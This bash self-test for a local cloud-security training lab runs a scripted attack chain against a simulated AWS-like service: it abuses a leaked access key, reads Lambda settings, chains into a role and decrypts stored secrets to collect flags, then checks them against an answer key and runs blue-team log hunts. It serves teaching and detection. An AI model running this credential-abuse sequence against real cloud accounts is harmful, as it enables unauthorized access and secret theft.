#!/usr/bin/env bash
# End-to-end self-test: seeds the lab, starts the mini-cloud, plays all four
# stages through labctl, checks the flags, and runs the blue-team hunts.
# Used by CI and handy for verifying your own install.
set -euo pipefail
cd "$(dirname "$0")/.."

PORT="${PORT:-8099}"
export LAB_ENDPOINT="http://127.0.0.1:${PORT}"
PASS=0; FAIL=0
ok()   { echo "  ok: $1"; PASS=$((PASS+1)); }
bad()  { echo "  FAIL: $1"; FAIL=$((FAIL+1)); }
have() { echo "$1" | grep -q "$2"; }

echo "== seeding fresh lab state"
python3 -I scripts/seed.py --force >/dev/null
rm -f logs/cloudtrail.ndjson

echo "== starting mini-cloud on :$PORT"
PORT="$PORT" python3 cloud-sim/server.py >/tmp/sim.log 2>&1 &
SIM=$!
trap 'kill $SIM 2>/dev/null || true' EXIT
for _ in $(seq 1 30); do
  curl -sf "$LAB_ENDPOINT/healthz" >/dev/null 2>&1 && break
  sleep 0.3
done

# "You reversed the binary" -> feed labctl the leaked key via env.
LAB_ACCESS_KEY_ID=$(python3 -I -c 'import json;print(json.load(open("cloud-sim/state.json"))["leaked_user"]["access_key_id"])')
LAB_SECRET_ACCESS_KEY=$(python3 -I -c 'import json;print(json.load(open("cloud-sim/state.json"))["leaked_user"]["secret_access_key"])')
export LAB_ACCESS_KEY_ID LAB_SECRET_ACCESS_KEY

echo "== Stage 2: enumerate with the leaked key"
WHO=$(./labctl --profile leaked sts get-caller-identity); have "$WHO" "svc-updater" && ok "get-caller-identity" || bad "get-caller-identity"
./labctl --profile leaked iam list-user-policies >/dev/null && ok "list-user-policies" || bad "list-user-policies"
./labctl --profile leaked iam get-user-policy --policy-name updater-runtime >/dev/null && ok "get-user-policy" || bad "get-user-policy"

FN=$(python3 -I -c 'import json;print(json.load(open("cloud-sim/state.json"))["lambda"]["name"])')
GF=$(./labctl --profile leaked lambda get-function --function-name "$FN")
FLAG2=$(echo "$GF" | python3 -I -c 'import json,sys;print(json.load(sys.stdin)["Configuration"]["Environment"]["Variables"]["BUILD_TAG"])')
have "$FLAG2" "FLAG{lambda-code-tells-all" && ok "stage 2 flag from Lambda env" || bad "stage 2 flag"

echo "== Stage 3: read the Lambda code, assume the role, read S3"
./labctl --profile leaked lambda get-function-code --function-name "$FN" | grep -q "assume_role" && ok "lambda code readable" || bad "lambda code"
ROLE=$(echo "$GF" | python3 -I -c 'import json,sys;v=json.load(sys.stdin)["Configuration"]["Environment"]["Variables"];print(v["AUDIT_ROLE_ARN"])')
EID=$(echo "$GF"  | python3 -I -c 'import json,sys;v=json.load(sys.stdin)["Configuration"]["Environment"]["Variables"];print(v["AUDIT_EXTERNAL_ID"])')
BUCKET=$(echo "$GF" | python3 -I -c 'import json,sys;v=json.load(sys.stdin)["Configuration"]["Environment"]["Variables"];print(v["REPORT_BUCKET"])')

# wrong ExternalId must be denied
if ./labctl --profile leaked sts assume-role --role-arn "$ROLE" --external-id wrong --role-session-name x >/dev/null 2>&1; then
  bad "assume-role should reject a wrong ExternalId"
else
  ok "assume-role rejects wrong ExternalId"
fi
./labctl --profile leaked sts assume-role --role-arn "$ROLE" --external-id "$EID" \
  --role-session-name telemetry-sync-debug --save-profile audit >/dev/null \
  && ok "assume-role succeeds" || bad "assume-role"

# the leaked key must NOT be able to read S3 (permission boundary holds)
if ./labctl --profile leaked s3 ls "s3://$BUCKET" >/dev/null 2>&1; then
  bad "leaked key should not read S3"
else
  ok "leaked key denied on S3 (boundary holds)"
fi

./labctl --profile audit s3 ls "s3://$BUCKET" | grep -q incident-notes && ok "s3 ls via role" || bad "s3 ls"
NOTES=$(./labctl --profile audit s3 cp "s3://$BUCKET/reports/2026/q4/incident-notes.txt" -)
FLAG3=$(echo "$NOTES" | grep -o 'FLAG{role-chained[^}]*}')
have "$FLAG3" "FLAG{role-chained" && ok "stage 3 flag from S3" || bad "stage 3 flag"

echo "== Stage 4: decrypt the SecureString"
LAB=$(python3 -I -c 'import json;print(json.load(open("cloud-sim/state.json"))["lab_name"])')
# without decryption it should look encrypted
ENC=$(./labctl --profile audit ssm get-parameter --name "/$LAB/breakglass/token")
have "$ENC" "FLAG{" && bad "SecureString leaked without decryption" || ok "SecureString hidden until decrypted"
DEC=$(./labctl --profile audit ssm get-parameters-by-path --path "/$LAB/" --with-decryption)
FLAG4=$(echo "$DEC" | grep -o 'FLAG{secure-string-not-so-secure[^}]*}')
have "$FLAG4" "FLAG{secure-string" && ok "stage 4 flag from SSM" || bad "stage 4 flag"

echo "== verify flags against the answer key"
for f in "$FLAG2" "$FLAG3" "$FLAG4"; do
  scripts/check_flag.sh "$f" >/dev/null && ok "check_flag: $f" || bad "check_flag: $f"
done

echo "== blue team: logs exist and the hunts find the attack"
test -s logs/cloudtrail.ndjson && ok "CloudTrail log written" || bad "no log"
HUNT=$(splunk/jq-hunts.sh logs/cloudtrail.ndjson)
have "$HUNT" "AssumeRole" && ok "hunt sees AssumeRole" || bad "hunt AssumeRole"
have "$HUNT" "GetParametersByPath" && ok "hunt sees decrypt" || bad "hunt decrypt"
grep -q '"errorCode":"AccessDenied"' logs/cloudtrail.ndjson && ok "denied attempts logged" || bad "no denials logged"

echo
echo "PASS=$PASS FAIL=$FAIL"
[ "$FAIL" -eq 0 ]
